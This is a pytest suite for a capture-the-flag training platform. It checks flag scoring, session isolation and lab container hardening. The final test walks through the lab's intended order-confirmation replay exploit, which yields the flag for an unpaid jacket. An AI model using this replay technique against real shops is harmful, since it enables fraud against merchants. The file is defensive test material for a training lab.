import os, re, tempfile, threading, urllib.request, urllib.error
os.environ["MISSION_DB"] = os.path.join(tempfile.mkdtemp(), "t38.db")
os.environ["MISSION_API_SECRET"] = "test-secret"
import pytest
from fastapi.testclient import TestClient
import labutil, main, docker_lab, db

client = TestClient(main.app)
P = "/api/m38"
FLAG_RE = re.compile(r"^YOJO_BIZLOGIC_REPLAY_\d{6}$")
FLAGS = {}


def login(e):
    return {"Authorization": "Bearer " + client.post(f"{P}/auth", json={"email": e}).json()["token"]}


@pytest.fixture
def fake_docker(monkeypatch):
    live = set()
    def start(sid, eh, m="x", code="", env=None, host=""):
        live.add(sid); FLAGS[sid] = code
        return (f"c-{sid}", f"n-{sid}", host)
    monkeypatch.setattr(docker_lab, "start", start)
    monkeypatch.setattr(docker_lab, "stop", lambda sid: live.discard(sid))
    monkeypatch.setattr(docker_lab, "is_running", lambda sid: sid in live)
    return live


def start(h):
    return client.post(f"{P}/session/start", headers=h).json()


def submit(h, sid, f):
    return client.post(f"{P}/submit", headers=h, json={"session_id": sid, "answer": f})


def test_reward_and_flag_format(fake_docker):
    assert db.MAX_XP["BIZ-06"] == 100
    s = start(login("a38@x.io"))
    assert s["host"].startswith("biz-06-") and FLAG_RE.match(FLAGS[s["session_id"]])


def test_correct_flag_awards_once(fake_docker):
    h = login("ok38@x.io"); s = start(h); sid, flag = s["session_id"], FLAGS[s["session_id"]]
    r = submit(h, sid, f"  {flag}\n").json()
    assert r["accepted"] and r["awarded"] == 100 and r["progress"]["xp"] == 100
    assert submit(h, sid, flag).json()["awarded"] == 0
    assert client.get(f"{P}/progress", headers=login("ok38@x.io")).json()["completed"]


@pytest.mark.parametrize("mut", [lambda f: f.upper() if f.islower() else f.lower(), lambda f: f[:-1], lambda f: f + "0", lambda f: "YOJO_BIZLOGIC_REPLAY_000000", lambda f: "nope"])
def test_wrong_flags_nothing(fake_docker, mut):
    h = login(f"w23{id(mut)}@x.io"); s = start(h)
    if mut(FLAGS[s["session_id"]]) == FLAGS[s["session_id"]]:
        pytest.skip("mutation noop")
    r = submit(h, s["session_id"], mut(FLAGS[s["session_id"]])).json()
    assert not r["accepted"] and r["awarded"] == 0 and r["progress"]["xp"] == 0


def test_concurrent_once(fake_docker):
    h = login("c38@x.io"); s = start(h); flag = FLAGS[s["session_id"]]
    out = []
    ts = [threading.Thread(target=lambda: out.append(submit(h, s["session_id"], flag).json()["awarded"])) for _ in range(8)]
    [t.start() for t in ts]; [t.join() for t in ts]
    assert sum(out) == 100


def test_isolation_and_no_leak(fake_docker):
    a, b = login("ia38@x.io"), login("ib38@x.io")
    sa, sb = start(a), start(b)
    assert submit(b, sb["session_id"], FLAGS[sa["session_id"]]).json()["accepted"] is False
    assert submit(b, sa["session_id"], FLAGS[sa["session_id"]]).status_code == 404
    assert client.post(f"{P}/submit", json={"session_id": sa["session_id"], "answer": "x"}).status_code == 401
    flag = FLAGS[sa["session_id"]]
    body = str(sa) + client.get(f"{P}/mission", headers=a).text + client.get(f"{P}/progress", headers=a).text
    assert flag not in body and flag.split("_")[-1] not in body


def test_docker_down(monkeypatch):
    monkeypatch.setattr(docker_lab, "start", lambda *a, **k: (_ for _ in ()).throw(docker_lab.DockerUnavailable()))
    assert client.post(f"{P}/session/start", headers=login("d38@x.io")).status_code == 503


@pytest.mark.docker
def test_real_lab_exploit_and_hardening():
    sid = "abcdef383838"
    flag = main.make_flag("YOJO_BIZLOGIC_REPLAY_")
    h = labutil.host(sid, "biz-06")
    try:
        name, net, _ = docker_lab.start(sid, "t", "BIZ-06", flag, None, host=h)
    except docker_lab.DockerUnavailable:
        pytest.skip("docker not available")
    try:
        import docker
        hc = docker.from_env().containers.get(name).attrs["HostConfig"]
        assert not hc["Privileged"] and hc["ReadonlyRootfs"] and not hc["PortBindings"]
        import time as _tt
        for _ in range(60):
            try:
                if labutil.req(h, "/healthz", "GET", timeout=4)[0] == 200:
                    break
            except Exception:
                pass
            _tt.sleep(1)
        ck = "session=x38"
        # normal cheap checkout -> confirmation (no flag)
        labutil.req(h, "/cart", "POST", "productId=3&quantity=1", ck)
        labutil.req(h, "/cart/checkout", "POST", "", ck)
        _, c1, _ = labutil.req(h, "/cart/order-confirmation?order-confirmation=true", "GET", None, ck)
        assert flag not in c1 and "Keyring" in c1
        # control: the jacket cannot be checked out normally
        labutil.req(h, "/cart", "POST", "productId=1&quantity=1", ck)
        _, ctrl, _ = labutil.req(h, "/cart/checkout", "POST", "", ck)
        assert flag not in ctrl and "not enough store credit" in ctrl.lower()
        # exploit: fresh session, cheap checkout, then replay confirmation on the jacket
        ck2 = "session=y38"
        labutil.req(h, "/cart", "POST", "productId=3&quantity=1", ck2)
        labutil.req(h, "/cart/checkout", "POST", "", ck2)
        labutil.req(h, "/cart/order-confirmation?order-confirmation=true", "GET", None, ck2)
        labutil.req(h, "/cart", "POST", "productId=1&quantity=1", ck2)   # add jacket, no checkout
        _, win, _ = labutil.req(h, "/cart/order-confirmation?order-confirmation=true", "GET", None, ck2)
        assert f"FLAG: {flag}" in win and "Leather Jacket" in win
    finally:
        docker_lab.stop(sid)
